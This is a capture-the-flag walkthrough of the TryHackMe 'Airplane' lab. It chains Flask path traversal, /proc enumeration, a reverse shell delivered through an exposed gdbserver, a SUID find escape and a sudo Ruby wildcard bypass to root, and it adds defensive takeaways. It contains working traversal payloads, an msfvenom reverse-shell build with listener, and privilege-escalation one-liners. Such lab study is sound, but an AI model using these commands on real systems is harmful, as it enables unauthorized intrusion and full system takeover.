# Airplane

![76 Airplane](../assets/airplane.jpg)

- **Room:** https://tryhackme.com/room/airplane
- **Difficulty:** Medium
- **Duration:** 60 min
- **Type:** Boot2root / CTF — path traversal in a Flask app, `/proc` enumeration to find an exposed gdbserver, then SUID and sudo-wildcard privilege escalation
- **Creator:** Not stated on the room page
- **Official description:** "Are you ready to fly?"

## Learning objectives

- Spot and exploit a path-traversal / local file inclusion (LFI) flaw in a file-serving parameter.
- Use Linux `/proc` through that flaw to enumerate listening ports and running processes you cannot see directly.
- Recognise an exposed `gdbserver` as unauthenticated remote code execution, and turn it into a shell.
- Escalate horizontally with a SUID binary, understanding real UID vs effective UID.
- Escalate to root through a wildcard `sudo` rule for an interpreter, where the path sudo checks is not the path the filesystem resolves.

## Tools used

Nmap for service enumeration, `curl` (optionally `dotdotpwn` or a small Python/`requests` loop) to drive the traversal and walk `/proc`, `msfvenom` to build a reverse-shell ELF, Netcat for the listener, and GDB to talk to the exposed `gdbserver` (Metasploit's `exploit/multi/gdb/gdb_server_exec` module is an alternative to the manual GDB route). On the target: `find` for SUID enumeration, `setpriv` (or an SSH key) to turn an effective UID into a usable session, and `sudo -l` plus Ruby for the final step. Everything runs against the lab machine only — start it from the room page and use the IP it is assigned.

## Diagrams

### Attack chain

```mermaid
flowchart LR
    A[Recon<br/>22 SSH, 8000 Werkzeug<br/>6048 unknown] --> B[Flask page parameter<br/>static/ + user input]
    B -->|path traversal<br/>../../../../etc/passwd| C[LFI<br/>carlos + hudson]
    C -->|/proc/net/tcp<br/>+ /proc/PID/cmdline| D[gdbserver<br/>0.0.0.0:6048]
    D -->|GDB remote put + run<br/>reverse-shell ELF| E[Shell as hudson]
    E -->|SUID /usr/bin/find<br/>owned by carlos| F[euid=carlos<br/>setpriv / SSH key]
    F -->|sudo ruby /root/*.rb<br/>traversal path| G[Root shell<br/>/root/root.txt]
```

*Diagram: each stage hands you the next — the traversal names the hidden service, the debugger gives a shell, and two separate local misconfigurations (SUID, then sudo) finish the climb. Diagram created for this writeup.*

### Why the sudo wildcard fails

```mermaid
flowchart TD
    A[carlos may run<br/>sudo /usr/bin/ruby /root/*.rb] --> B{What does sudo<br/>check?}
    B -->|String match<br/>against the pattern| C["/root/../home/carlos/script.rb<br/>starts with /root/ and<br/>ends with .rb — matches"]
    C --> D{What does the<br/>filesystem open?}
    D -->|Path resolution<br/>collapses ..| E[/home/carlos/script.rb<br/>a file carlos controls]
    E --> F[Ruby runs it as root<br/>exec /bin/sh]
    F --> G[Root shell]
```

*Diagram: sudo matched the spelling of the path, not the file it resolves to — and Ruby, a general-purpose interpreter, happily executes whatever file it is handed. Diagram created for this writeup.*

## Methodology

### 1. Recon

Start the lab machine, note its IP, add the hostname the app expects, and scan:

```bash
echo "<target-ip> airplane.thm" | sudo tee -a /etc/hosts
nmap -sC -sV -v <target-ip>
```

You should see SSH on port 22 and a Werkzeug (Python/Flask) HTTP server on port 8000. A fuller scan may also show port 6048, which Nmap can only guess at (it has been labelled `x11?`) — do not trust that label yet; identifying that service is the heart of the room. Browsing to the web service redirects to:

```text
http://airplane.thm:8000/?page=index.html
```

That `page` parameter, naming a file to serve, is the obvious thing to test for path traversal.

### 2. Path traversal in the `page` parameter

Try walking up out of the web root to a known file. Three levels up is not enough ("Page not found"); four works:

```bash
curl 'http://airplane.thm:8000/?page=../../../../etc/passwd'
```

(Automating the depth search with `dotdotpwn -m http-url -u 'http://airplane.thm:8000/?page=TRAVERSAL' -f /etc/passwd -k 'root:' -b -q` reaches the same result.) `/etc/passwd` reveals two non-system users: `carlos` (UID 1000) and `hudson` (UID 1001). Reading the application source confirms why this works:

```bash
curl 'http://airplane.thm:8000/?page=../app.py'
```

The root route builds the path by simple concatenation — `page = 'static/' + request.args.get('page')` — and serves it with `send_file` if it exists. There is no check that the resolved path stays inside `static/`, so `../` sequences escape it entirely. The only other route, `/airplane`, renders a static template and is a dead end. The lesson generalises: a prefix is not a boundary; only canonicalising the resolved path and verifying it stays under the intended directory is.

### 3. Enumerating through `/proc`: finding the hidden service

A file-read primitive that can reach `/proc` can answer questions the network scan cannot. First, the listening sockets:

```bash
curl 'http://airplane.thm:8000/?page=../../../../proc/net/tcp'
```

Rows with `0A` in the `st` column are in LISTEN state, and `local_address` is hex `ADDRESS:PORT`. Alongside SSH (`00000000:0016` = 0.0.0.0:22) and the web app (`00000000:1F40` = 0.0.0.0:8000) sits `00000000:17A0` = 0.0.0.0:**6048** — a service bound to every interface, running under the same UID as the web app (`hudson`). Port 6048 is nominally X11 (`DISPLAY=:48`), but probing it as an X server gets nowhere, so identify the process itself. Get your own PID via `/proc/self/status`, then walk neighbouring PIDs' command lines:

```bash
curl 'http://airplane.thm:8000/?page=../../../../proc/self/status' | grep -E '^Pid'

for pid in $(seq 400 531); do \
  curl -s "http://airplane.thm:8000/?page=../../../../proc/${pid}/cmdline" | \
    grep -av 'Page not found' | tr '\0' ' '; echo; \
done
```

(Adjust the PID range to your instance, or use a short Python `requests` loop over PIDs 1–1000 discarding "Page not found" responses — same idea.) One entry gives the game away:

```text
/usr/bin/gdbserver 0.0.0.0:6048 airplane
```

`gdbserver` is the remote-debugging stub for GDB: it runs a program on the target and lets a developer on another machine control it. Exposed on the network with no authentication, it is effectively unauthenticated remote code execution as the user running it — `hudson`.

### 4. Reverse shell via gdbserver

Build a reverse-shell ELF, start a listener, then use GDB's extended-remote protocol to upload and run it:

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<your-ip> LPORT=4444 \
  PrependFork=true -f elf -o binary.elf
chmod +x binary.elf
nc -nlvp 4444
```

```bash
gdb binary.elf
```

```text
(gdb) target extended-remote tcp:<target-ip>:6048
(gdb) remote put binary.elf /tmp/binary.elf
(gdb) set remote exec-file /tmp/binary.elf
(gdb) run
```

`target extended-remote` connects to the gdbserver, `remote put` transfers your binary onto the target, `set remote exec-file` points the debugger at it, and `run` executes it — the listener catches a shell as `hudson` (`uid=1001(hudson)`). Keep the two addresses straight: the GDB target is the lab machine's IP, while `LHOST` is your own VPN/AttackBox address. (Metasploit's `exploit/multi/gdb/gdb_server_exec` automates the same trick and lands a Meterpreter session instead.)

### 5. Horizontal escalation: SUID `find` to carlos

`hudson` has nothing interesting at home and no sudo rights, so inventory SUID binaries:

```bash
find / -type f -perm /4000 -exec ls -la {} \; 2>/dev/null
```

`/usr/bin/find` stands out: it is not normally SUID, and here it is owned by `carlos`. Since `find` can execute commands (`-exec`), the classic GTFOBins move gives a shell carrying carlos's effective UID — note `-p`, needed on Ubuntu so `/bin/sh` does not drop privileges:

```bash
find . -exec /bin/sh -p \; -quit
id
# uid=1001(hudson) gid=1001(hudson) euid=1000(carlos) groups=1001(hudson)
```

That `euid=carlos` is real power but not yet a normal carlos login: the real UID is still `hudson`, which trips up `sudo` and file-ownership checks. Two ways to make it a stable carlos context:

- **Promote the real UID** with `setpriv` from inside the SUID shell:

  ```bash
  setpriv --ruid 1000 /bin/bash -i
  ```

- **Plant an SSH key**: write your public key to `/home/carlos/.ssh/authorized_keys` (directory mode 700, file mode 600), then `ssh -i <your-key> carlos@airplane.thm` for a clean interactive session.

Either way you can now read the user flag:

```bash
cat /home/carlos/user.txt
```

**Answer — user flag: Verify in lab (`cat /home/carlos/user.txt` as carlos; the value is not published in text in the walkthroughs checked).**

### 6. Vertical escalation: the sudo Ruby wildcard

Check what carlos may run with sudo:

```bash
sudo -l
# User carlos may run the following commands on airplane:
#     (ALL) NOPASSWD: /usr/bin/ruby /root/*.rb
```

This looks narrow — Ruby scripts under `/root` only — but it fails twice over. Ruby is a general-purpose interpreter, so "run a Ruby script as root" is already "run arbitrary code as root" if you control the script. And the wildcard is matched as a string, not against the resolved path, so a path that *spells* `/root/.../*.rb` but *resolves* elsewhere passes the check. Write a one-line script in a directory you control and reach it through `..`:

```bash
echo 'exec "/bin/sh"' > /home/carlos/script.rb
sudo /usr/bin/ruby /root/../home/carlos/script.rb
id
# uid=0(root) gid=0(root) groups=0(root)
cat /root/root.txt
```

(A script under `/tmp` reached as `/root/../tmp/shell.rb` works the same way.) The fix is to never pair sudo with an interpreter or a wildcard: allow one fixed, root-owned program with a narrow purpose, and canonicalise paths before trusting them.

**Answer — root flag: Verify in lab (`cat /root/root.txt` in the root shell; the value is not published in text in the walkthroughs checked — it is redacted where shown).**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | What is user.txt | Verify in lab — `cat /home/carlos/user.txt` from the carlos context reached via SUID `/usr/bin/find` (value not published in text) |
| 1 | What is root.txt | Verify in lab — `cat /root/root.txt` in the root shell from the `sudo /usr/bin/ruby /root/../home/carlos/script.rb` escalation (value not published in text) |

Note: 2 entries (1 task) — 0 published answers and 2 "Verify in lab" values. Verification: the official room page at the URL above confirms the title, the description "Are you ready to fly?", a deployable lab machine, and exactly these two questions; the fetched room text does not state a difficulty, duration, creator, or learning objectives, so the creator field says so and the objectives above are derived from the room's tasks; difficulty Medium, duration 60 min, and the slug `airplane` are verified against Bharat's completed-list card (2026-12-13). The full attack chain (Flask `page` traversal with the `static/` concatenation flaw, users `carlos` UID 1000 / `hudson` UID 1001, `/proc/net/tcp` hex port `17A0` = 6048, `/proc/<PID>/cmdline` revealing `/usr/bin/gdbserver 0.0.0.0:6048 airplane`, GDB `remote put` reverse shell as hudson, SUID `/usr/bin/find` owned by carlos with `find . -exec /bin/sh -p \; -quit`, and `sudo -l` showing `(ALL) NOPASSWD: /usr/bin/ruby /root/*.rb` bypassed via a `/root/../` traversal path) is agreed by two independent detailed walkthroughs, with a third shorter account corroborating the traversal, gdbserver identification, SUID step, and Ruby sudo rule. Neither flag value is published in text — one walkthrough states only the paths (`/home/carlos/user.txt`, `/root/root.txt`), the other explicitly redacts flag values — so no values are claimed and each row gives the exact command that prints the answer in the lab. Minor variations between accounts, none affecting the answers: one scan initially showed only ports 22 and 8000 (6048 found via `/proc`), the other saw 6048 in Nmap labelled `x11?`; traversal is written both as `../../../../` and `./../../../../`; the uploaded ELF lands in `/tmp` in one account and `/home/hudson` in the other; and the euid-to-carlos transition is done via `setpriv --ruid 1000` in one and via an SSH `authorized_keys` session in the other — both routes are documented above. The Metasploit `gdb_server_exec` alternative is single-source (the shorter account) and is presented only as an alternative to the manual GDB route.

## Key takeaways

- **A path prefix is not a sandbox** — `'static/' + page` let `../../../../etc/passwd` straight out of the web root. Canonicalise the resolved path and reject anything outside the intended directory, or serve files by allowlisted logical name.
- **LFI plus `/proc` is enumeration superpower** — `/proc/net/tcp` exposed a listener the first scan missed, and `/proc/<PID>/cmdline` named it exactly. A file-read flaw reads the operating system's own bookkeeping too.
- **Never expose a debugger** — `gdbserver` on 0.0.0.0:6048 with no authentication is unauthenticated remote code execution as `hudson`, by design. Debug services belong on isolated interfaces, if they exist at all outside development.
- **SUID on a general-purpose tool is a user switch** — SUID `find` owned by carlos turned hudson into `euid=carlos` via `-exec`. Audit SUID bits; broad utilities should never carry them.
- **Effective UID is not a login** — `euid=carlos` with real UID hudson still failed sudo/ownership expectations until promoted with `setpriv` or converted into a real SSH session. Know which identity each check actually looks at.
- **Wildcards and interpreters do not belong in sudoers** — `/usr/bin/ruby /root/*.rb` matched the spelling `/root/../home/carlos/script.rb` while the filesystem opened carlos's own script, as root. Allow fixed, root-owned programs only.

## Sources

- Official room: https://tryhackme.com/room/airplane
